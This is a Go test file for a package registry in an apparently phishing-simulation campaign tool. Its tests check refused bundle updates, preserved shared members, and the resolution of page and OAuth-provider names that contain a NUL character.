	_, ae, err := h.apply(bundle, v2, fetchFrom(v2, b))
	if err == nil {
		t.Fatal("update naming a dropped member page succeeded")
	}
	if !strings.Contains(err.Error(), `"Kit"`) ||
		!strings.Contains(err.Error(), `"A page"`) ||
		!strings.Contains(err.Error(), "ns/a") {
		t.Fatalf("error does not name the template and entity: %v", err)
	}
	if _, wrote := ae.Details["rollback"]; wrote {
		t.Fatal("refusal should come before any write")
	}
	if h.isInstalled(&regID, "ns/b") {
		t.Fatal("new member installed by a refused update")
	}
	if ms := h.memberIDs(bundle.ID); len(ms) != 1 || !ms[*aIP.ID] {
		t.Fatalf("bundle members changed: %v", ms)
	}
	if _, ok := h.pageIDByName("A page"); !ok {
		t.Fatal("dropped member page removed by a refused update")
	}
	if got := h.installed(&regID, "ns/bundle").Version; got != "1.0.0" {
		t.Fatalf("bundle version advanced to %s", got)
	}

	// another bundle links the member, so the update only unlinks it.
	other := typedPackage("ns/other", "bundle", "1.0.0", "", nil, "ns/a")
	h.install(&regID, "ns/other", nil, fetchFrom(other, a))
	if _, _, err := h.apply(bundle, v2, fetchFrom(v2, b)); err != nil {
		t.Fatalf("update with the member kept by another bundle: %v", err)
	}
	if !h.isInstalled(&regID, "ns/a") {
		t.Fatal("member another bundle links was removed")
	}
	if got := h.installed(&regID, "ns/bundle").Version; got != "2.0.0" {
		t.Fatalf("bundle version = %s", got)
	}
}

// TestUpdateDeclaredNULPageName updates a package to a version that adds a
// page whose name holds a NUL (a YAML "\0" escape) and a campaign template
// naming it. The plan finds the page among the names the version declares on
// both engines, and the template is wired to it.
func TestUpdateDeclaredNULPageName(t *testing.T) {
	h := newRegFixture(t)
	ip := h.withUpdateDeps("ns/kit")
	pkg, docs := pageDocs("Login", "login.html", "<html>v1</html>")
	if _, err := h.reconcile(pkg, docs, nil); err != nil {
		t.Fatalf("install: %v", err)
	}
	v2 := yamlPackage("ns/kit", "1.1.0", `
pages:
  - name: Login
    file: login.html
  - name: "Portal\0"
    file: portal.html
campaignTemplates:
  - name: Kit
    landingPage: "Portal\0"
`, map[string]string{"login.html": "<html>v1</html>", "portal.html": "<html>portal</html>"})
	if _, _, err := h.apply(ip, v2, nil); err != nil {
		t.Fatalf("update adding a page with a NUL in its name: %v", err)
	}
	portalID, ok := h.pageIDByName("Portal\x00")
	if !ok {
		t.Fatal("page Portal not created")
	}
	rows := h.campaignTemplateRows()
	if len(rows) != 1 {
		t.Fatalf("campaign template rows = %d", len(rows))
	}
	ct, err := h.s.CampaignTemplateRepository.GetByID(h.ctx, rows[0].ResourceID, &repository.CampaignTemplateOption{})
	if err != nil {
		t.Fatalf("template: %v", err)
	}
	if lp, lerr := ct.LandingPageID.Get(); lerr != nil || lp.String() != portalID.String() {
		t.Fatal("template not wired to the new page")
	}
}

// TestUpdateDeclaredNULOAuthProvider updates an api sender package to a
// version that adds an oauth provider whose name holds a NUL and a sender
// naming it. The plan finds the provider among the names the version
// declares on both engines, and the sender is bound to it.
func TestUpdateDeclaredNULOAuthProvider(t *testing.T) {
	h := newForeignKeyRegFixture(t)
	regID := uuid.New()
	ip := h.install(&regID, "ns/graph", nil, fetchFrom(oauthSenderPackage()))
	v2 := typedPackage("ns/graph", "apisender", "1.1.0",
		oauthProviderYAML("Graph", `"Graph\0Two"`)+graphSenderYAML("Graph")+`  - name: Graph Sender Two
    requestMethod: POST
    requestURL: https://graph.example.test/send
    requestBody: "{}"
    expectedResponseStatusCode: 202
    oauthProvider: "Graph\0Two"
`, nil)
	if _, _, err := h.apply(ip, v2, fetchFrom(v2)); err != nil {
		t.Fatalf("update adding an oauth provider with a NUL in its name: %v", err)
	}
	twoID, err := h.resolveOAuthProviderID("Graph\x00Two")
	if err != nil {
		t.Fatalf("new provider: %v", err)
	}
	if got := h.senderProvider("Graph Sender Two"); got == nil || *got != *twoID {
		t.Fatal("new sender not bound to the new provider")
	}
}
